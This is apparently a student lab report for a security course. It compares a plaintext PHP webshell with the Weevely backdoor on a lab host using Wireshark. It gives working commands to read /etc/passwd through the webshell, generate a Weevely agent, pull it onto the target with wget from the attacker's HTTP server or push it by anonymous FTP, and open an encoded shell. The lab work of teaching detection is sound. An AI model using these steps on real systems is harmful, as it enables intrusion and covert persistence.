# SEC-335 Activity 8.1 - Weevely
---

## 📋 Table of Contents

- [Lab Overview](#-lab-overview)
- [Pre-Lab Setup & Connectivity Checks](#-pre-lab-setup--connectivity-checks)
- [Deliverable 1 — Wireshark Capture of Traditional Webshell](#-deliverable-1--wireshark-capture-of-traditional-webshell)
- [Deliverable 2 — Weevely Agent Creation & Session](#-deliverable-2--weevely-agent-creation--session)
- [Deliverable 3 — Wireshark Capture of Encoded Weevely Traffic](#-deliverable-3--wireshark-capture-of-encoded-weevely-traffic)
- [Issues Encountered & Resolutions](#-issues-encountered--resolutions)
- [Reflections](#-reflections)

---

## 🎯 Lab Overview

This lab investigates the difference between a traditional PHP webshell and the Weevely post-exploitation framework. The core objective is to demonstrate — using Wireshark — that traditional webshells send data in cleartext (easily detected by IDS/IPS), while Weevely encodes its traffic to evade detection.

| Detail | Value |
|--------|-------|
| Target Machine (pippin) | 10.0.5.25 |
| Attacker Machine | Kali Linux |
| Traditional Webshell URL | http://10.0.5.25/upload/webshell.php |
| Weevely Agent URL | http://10.0.5.25/upload/wu_agent.php |
| Tools Used | Weevely 4.0.1, Wireshark, curl, Python HTTP server |

---

## 🔧 Pre-Lab Setup & Connectivity Checks

Before beginning the deliverables, connectivity to the target was verified and the existing traditional webshell was confirmed to be operational.

### 2.1 — Verify Network Connectivity

**Command:**
```bash
ping 10.0.5.25
```

**Result:** Received ICMP replies from 10.0.5.25, confirming network reachability.

---

### 2.2 — Confirm Traditional Webshell is Working

**Command:**
```bash
curl "http://10.0.5.25/upload/webshell.php?cmd=id"
```

**Result:**
```
uid=48(apache) gid=48(apache) groups=48(apache)
```

The webshell executed successfully, confirming it is running as the apache user.

---

### 2.3 — Fix Weevely Python 3.13 Compatibility Error

On first run, Weevely threw the following error:
```
ModuleNotFoundError: No module named 'telnetlib'
```

Python 3.13 removed the `telnetlib` standard library module that Weevely depends on. Two steps were taken to resolve this:

**Step 1 — Install telnetlib3 replacement:**
```bash
pip install telnetlib3 --break-system-packages
```

**Step 2 — Patch the Weevely backdoor module:**
```bash
sudo nano /usr/share/weevely/modules/backdoor/tcp.py
```

Line 6 originally read:
```python
import telnetlib
```

Replaced with:
```python
try:
    import telnetlib
except ImportError:
    import telnetlib3 as telnetlib
```

> **NOTE:** The `telnetlib` module was officially removed in Python 3.13. Any updated Kali install will hit this error. The patch above resolves it in-place without breaking the rest of Weevely.

---

## 📊 Deliverable 1 — Wireshark Capture of Traditional Webshell

**Goal:** Show that a traditional PHP webshell transmits `/etc/passwd` in complete plaintext — fully readable by Wireshark and any IDS/IPS watching the network.

### 3.1 — Start Wireshark with Capture Filter

**Steps taken:**

- Launched Wireshark: `sudo wireshark &`
- Selected the network interface facing pippin (eth0 / wg0)
- Set capture filter to: `port 80` — entered **before** starting capture
- Clicked the blue shark fin button to begin capture

> **NOTE:** The capture filter must be set before clicking Start — it cannot be changed once a capture is running.

---

### 3.2 — Trigger the Webshell to Dump /etc/passwd

**Command used:**
```bash
curl "http://10.0.5.25/upload/webshell.php?cmd=cat+/etc/passwd"
```

The complete `/etc/passwd` file was printed to the terminal. The URL alone reveals the command being run.

---

### 3.3 — Follow TCP Stream in Wireshark

**Steps taken:**

- Stopped the Wireshark capture
- Located the HTTP GET packet in the packet list
- Right-clicked the packet → **Follow → TCP Stream**
- The stream window showed the full HTTP request and response

**What was visible in the stream:**

- HTTP GET request containing `cmd=cat /etc/passwd` in **plaintext**
- HTTP headers: `X-Powered-By: PHP/7.3.31`, `Content-Type: text/html; charset=UTF-8`
- Full `/etc/passwd` contents **readable** in the response body

This confirms that traditional webshells offer zero obfuscation. A network analyst or IDS monitoring port 80 traffic would immediately see both the command issued and its output.

<img width="684" height="640" alt="image" src="https://github.com/user-attachments/assets/aeddaf31-4525-4cbe-a95f-0f56dd915fa1" />

---

## 🔐 Deliverable 2 — Weevely Agent Creation & Session

**Goal:** Generate a uniquely named PHP backdoor, upload it to pippin, and establish an interactive Weevely shell session.

### 4.1 — Generate the Weevely PHP Agent

**Command:**
```bash
weevely generate mysecretpass123 /tmp/wu_agent.php
```

**Result:** A PHP file was written to `/tmp/wu_agent.php` containing heavily obfuscated PHP. Inspecting it with `cat` confirmed it is not human-readable — this is the backdoor payload.

**Verify file exists:**
```bash
ls -lh /tmp/wu_agent.php
```

---

### 4.2 — Check Upload Directory on Pippin

**Command:**
```bash
curl "http://10.0.5.25/upload/webshell.php?cmd=ls+-la+/var/www/html/upload"
```

The directory was writable by the apache user. Several other student agents were already present in the directory.

---

### 4.3 — Upload Attempt 1: curl POST (Failed)

**Command:**
```bash
curl -F "file=@/tmp/wu_agent.php" http://10.0.5.25/upload/
```

**Result:**
```
404 Not Found — The requested URL /upload/ was not found on this server.
```

There was no upload form handler at the `/upload/` URL root. The curl POST failed. An alternative method was needed.

---

### 4.4 — Upload via Python HTTP Server + wget through Webshell (Successful)

Since curl POST failed, a Python HTTP server was hosted on Kali so pippin could pull the file down directly using the existing webshell.

**Step 1 — Find your Kali IP:**
```bash
ip addr show eth0
```

Note your IP you will need it in the next step

**Step 2 — Start a Python HTTP server from /tmp on Kali:**
```bash
cd /tmp
python3 -m http.server 8080
```

**Step 3 — In another terminal - use the webshell to download it:**
```bash
curl "http://10.0.5.25/upload/webshell.php?cmd=wget+http://<YOUR-KALI-IP>:8080/wu_agent.php+-O+/var/www/html/upload/wu_agent.php"
```

**Step 4 — Verify the upload:**
```bash
curl "http://10.0.5.25/upload/webshell.php?cmd=ls+-la+/var/www/html/upload"
```

`wu_agent.php` appeared at the bottom of the listing, confirming it was successfully transferred.

> **Alternative Upload Method — FTP:** If the Python HTTP server method does not work in your environment, pippin also accepts anonymous FTP logins with write access to the upload directory:
> ```bash
> ftp 10.0.5.25
> Name: anonymous
> Password: [blank — press Enter]
> ftp> cd upload
> ftp> lcd /tmp
> ftp> put wu_agent.php
> ftp> bye
> ```

---

### 4.5 — Connect to the Agent with Weevely

**Command:**
```bash
weevely http://10.0.5.25/upload/wu_agent.php mysecretpass123
```

**Weevely output:**
```
[+] weevely 4.0.1

[+] Target:   10.0.5.25
[+] Session:  /root/.weevely/sessions/10.0.5.25/wu_agent_0.session

[+] Browse the filesystem or execute commands starts the connection
[+] to the target. Type :help for more information.

weevely>
```

---

### 4.6 — Confirm Shell Access

**Commands run inside the Weevely shell:**
```bash
weevely> id
uid=48(apache) gid=48(apache) groups=48(apache)

pippin:/var/www/html/upload $ whoami
apache
```

Shell access confirmed as the apache user. The prompt showed `pippin:/var/www/html/upload $` confirming the working directory on the target.

<img width="630" height="311" alt="image" src="https://github.com/user-attachments/assets/30ab39b5-079b-465b-8ffc-a3f52acf4326" />
---

## 🔍 Deliverable 3 — Wireshark Capture of Encoded Weevely Traffic

**Goal:** Capture a Weevely session in Wireshark and demonstrate that — unlike Deliverable 1 — all traffic is encoded and unreadable to a network analyst or IDS.

### 5.1 — Start Fresh Wireshark Capture

- Opened a new Wireshark capture session
- Set capture filter: `port 80`
- Started the capture **before** launching Weevely

---

### 5.2 — Run cat /etc/passwd Through the Weevely Session

**Commands:**
```bash
weevely http://10.0.5.25/upload/wu_agent.php mysecretpass123
cat /etc/passwd
```

The `/etc/passwd` output appeared in the Weevely terminal as expected. However, the network traffic carrying this exchange looked completely different from Deliverable 1.

---

### 5.3 — Follow TCP Stream in Wireshark

**Steps taken:**

- Stopped the Wireshark capture
- Located HTTP POST packets destined for `/upload/wu_agent.php`
- Right-clicked → **Follow → TCP Stream**

**What was visible in the stream:**

- HTTP POST requests — no readable commands in the URL or parameters
- Request and response bodies contained only encoded/obfuscated strings
- Example of what appeared: `4TP4b8xF2TYoYNGC3b01bfeea7f4S6sDo...` (base64-like garbage)
- Neither the command (`cat /etc/passwd`) nor any of its output was readable

<img width="685" height="547" alt="image" src="https://github.com/user-attachments/assets/da5c50a2-03ee-4ae4-aa8d-8bb0a84e3f6e" />

---

### 5.4 — Comparison: Plaintext vs. Encoded Traffic

| Traditional Webshell (Deliverable 1) | Weevely Agent (Deliverable 3) |
|--------------------------------------|-------------------------------|
| `cmd=cat+/etc/passwd` visible in URL | No readable parameters — POST only |
| `/etc/passwd` readable in HTTP response | Output is encoded — unreadable |
| IDS can flag `cmd=` and shell keywords | Traffic looks like normal HTTP POST data |
| Zero obfuscation | HTTP covert channel — blends in |

---

## 💡 Reflections

This lab made the stealth difference between the two approaches concrete and immediately visible. Seeing `cmd=cat+/etc/passwd` in plaintext in a Wireshark stream makes it obvious why signature-based IDS systems can trivially catch traditional webshell activity.

Weevely's approach — encoding all communication as standard HTTP POST requests — is significantly more realistic as an attacker tool. To a network monitor, the traffic is indistinguishable from normal web activity. This reinforces a core offensive security principle: the best attacks blend into legitimate traffic patterns.

The Python 3.13 `telnetlib` removal was an unexpected but realistic obstacle. Diagnosing a missing module error, locating the responsible source file, and patching it in-place is exactly the kind of practical problem-solving that real engagements require. Tools do not always work out of the box.

The failed curl POST upload and the pivot to the Python HTTP server + wget method also reflected real methodology — when one vector is blocked, enumerate alternatives systematically. Being able to use the existing webshell as a downloader to pull your payload from Kali is a solid technique.

---